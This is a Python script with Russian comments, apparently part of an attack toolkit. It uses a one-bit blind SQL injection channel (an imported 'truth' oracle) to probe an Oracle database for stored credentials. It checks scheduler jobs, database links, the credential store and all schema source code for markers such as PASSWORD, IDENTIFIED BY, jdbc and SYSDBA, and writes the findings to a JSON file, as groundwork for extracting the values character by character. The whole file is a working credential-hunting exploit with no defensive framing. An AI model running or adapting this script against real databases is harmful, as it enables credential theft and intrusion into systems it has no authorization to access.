"""Поиск учётных данных приложения: задания планировщика и ссылки на БД.

Канал даёт один бит, поэтому сначала идут дешёвые проверки «есть ли признак»
по одному токену, и только потом — посимвольное чтение найденного значения.

    python3 cred_hunt.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'

PROBES = [
    # задания планировщика
    ("задание: есть признак «PROCEDURE»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'PROCEDURE')!=0)"),
    ("задание: есть признак «BEGIN»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'BEGIN')!=0)"),
    ("задание: есть признак «@» (DSN)", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'@')!=0)"),
    ("задание: есть признак «1521»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'1521')!=0)"),
    ("задание: есть признак «USER»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'USER')!=0)"),
    ("задание: есть признак «PASSWORD»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'PASSWORD')!=0)"),
    ("задание: есть признак «SELECT»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'SELECT')!=0)"),
    ("задание: есть признак «SYSDBA»", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_ACTION,'SYSDBA')!=0)"),
    ("задание: есть «EXTERNAL» (тип)", "EXISTS(SELECT 1 FROM USER_SCHEDULER_JOBS WHERE INSTR(JOB_TYPE,'EXTERNAL')!=0)"),
    # ссылки на базу — в старых версиях Oracle пароль лежит в самой ссылке
    ("ссылки БД: есть", "EXISTS(SELECT 1 FROM USER_DB_LINKS)"),
    ("ссылки БД: есть «@»", "EXISTS(SELECT 1 FROM USER_DB_LINKS WHERE INSTR(DB_LINK,'@')!=0)"),
    ("ссылки БД: есть «PASSWORD»", "EXISTS(SELECT 1 FROM USER_DB_LINKS WHERE INSTR(DB_LINK,'PASSWORD')!=0)"),
    # внешние учётные данные Oracle (wallet / credential store)
    ("внешние учётные данные: есть", "EXISTS(SELECT 1 FROM USER_CREDENTIALS)"),
    # текст исходников всех схем — конфигурация развёртывания
    ("исходники: «jdbc»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'jdbc')!=0)"),
    ("исходники: «password»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'password')!=0)"),
    ("исходники: «1521»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'1521')!=0)"),
    ("исходники: «DBMS_SCHEDULER»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_SCHEDULER')!=0)"),
    ("исходники: «IDENTIFIED BY»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'IDENTIFIED BY')!=0)"),
    ("исходники: «SYS_CONTEXT»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'SYS_CONTEXT')!=0)"),
    ("исходники: «DBMS_XMLGEN»", "EXISTS(SELECT 1 FROM ALL_SOURCE WHERE INSTR(TEXT,'DBMS_XMLGEN')!=0)"),
]


def main():
    out = {}
    for name, cond in PROBES:
        try:
            value = truth(cond, anchored=True)
        except Exception as exc:  # noqa: BLE001
            value = 'ошибка: %s' % str(exc)[:40]
        out[name] = value
        print('  %-36s -> %s' % (name, value), flush=True)
    path = os.path.join(DATA, 'cred_hunt.json')
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
